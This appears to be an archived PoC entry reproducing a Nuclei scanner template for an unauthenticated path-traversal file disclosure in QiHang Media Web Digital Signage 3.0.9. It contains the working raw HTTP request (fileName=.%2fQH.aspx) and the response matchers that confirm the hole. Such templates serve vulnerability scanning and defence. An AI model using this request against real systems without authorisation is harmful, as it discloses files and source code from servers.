---
title: 'qihang-media-lfi: QiHang Media Web (QH.aspx) Digital Signage 3.0.9 - Arbitrary File Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: qihang media web digital signage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qihang-media-lfi.yaml
biupoc_url: https://poc.biu.life/ti/mW5yolxH6g8L_cG8pRQYcUzx764eWeyEgLjMYo1jXSYbtg7JaIT9lEz2milPT6k5-y7Uuk66WuewbK94dBi10inWqyyUUYuF7xWLwb6V_W_UMiIMo2zUm1pvOx_Lj0exs01ZjllFhsACVYXW3KebEzA
references:
- https://www.exploit-db.com/exploits/48750
- https://www.vulncheck.com/advisories/qihang-media-web-digital-signage-unauthenticated-arbitrary-file-disclosure
- https://github.com/advisories/GHSA-2fqg-hhc5-9x33
- https://nvd.nist.gov/vuln/detail/CVE-2020-36899
- https://www.zeroscience.mk/
- https://www.vulncheck.com/advisories/qihang-media-web-digital-signage-unauthenticated-arbitrary-file-deletion
- https://cxsecurity.com/issue/WLB-2020080059
---

# qihang-media-lfi: QiHang Media Web (QH.aspx) Digital Signage 3.0.9 - Arbitrary File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mW5yolxH6g8L_cG8pRQYcUzx764eWeyEgLjMYo1jXSYbtg7JaIT9lEz2milPT6k5-y7Uuk66WuewbK94dBi10inWqyyUUYuF7xWLwb6V_W_UMiIMo2zUm1pvOx_Lj0exs01ZjllFhsACVYXW3KebEzA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：qihang media web digital signage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The QiHang Media Web application suffers from an unauthenticated file disclosure vulnerability when input passed thru the filename parameter when using the download action or thru path parameter whenusing the getAll action is not properly verified before being used. This can be exploited to disclose contents of files and directories from local resources.

## PoC

```yaml
id: qihang-media-lfi

info:
  name: QiHang Media Web (QH.aspx) Digital Signage 3.0.9 - Arbitrary File Disclosure
  author: gy741
  severity: high
  description: The QiHang Media Web application suffers from an unauthenticated file disclosure vulnerability when input passed thru the filename parameter when using the download action or thru path parameter when using the getAll action is not properly verified before being used. This can be exploited to disclose contents of files and directories from local resources.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2020-5581.php
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: qihang,lfi,disclosure,vuln

http:
  - raw:
      - |
        GET /QH.aspx?responderId=ResourceNewResponder&action=download&fileName=.%2fQH.aspx HTTP/1.1
        Host: {{Hostname}}
        Connection: close

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "filename=QH.aspx"
          - "application/zip"
        condition: and

      - type: word
        words:
          - "QH.aspx.cs"
          - "QiHang.Media.Web.QH"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009da4aaf80bd3521ec3d2b5ddb11457fd668410a20ac5ea30ac143c8ab81cce4a022100a4cf8450229a0e46f7124ab4264a22989801115d187924c5eab57c3caa9d6da7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_qihang-media-lfi-qihang-media-web-qh-aspx-digital-signage-3-0-9-arbitrary-file-disclosure.yaml`](../../pocs/2025/2025_qihang-media-lfi-qihang-media-web-qh-aspx-digital-signage-3-0-9-arbitrary-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qihang-media-lfi.yaml
- https://www.exploit-db.com/exploits/48750
- https://www.vulncheck.com/advisories/qihang-media-web-digital-signage-unauthenticated-arbitrary-file-disclosure
- https://github.com/advisories/GHSA-2fqg-hhc5-9x33
- https://nvd.nist.gov/vuln/detail/CVE-2020-36899
- https://www.zeroscience.mk/
- https://www.vulncheck.com/advisories/qihang-media-web-digital-signage-unauthenticated-arbitrary-file-deletion
- https://cxsecurity.com/issue/WLB-2020080059
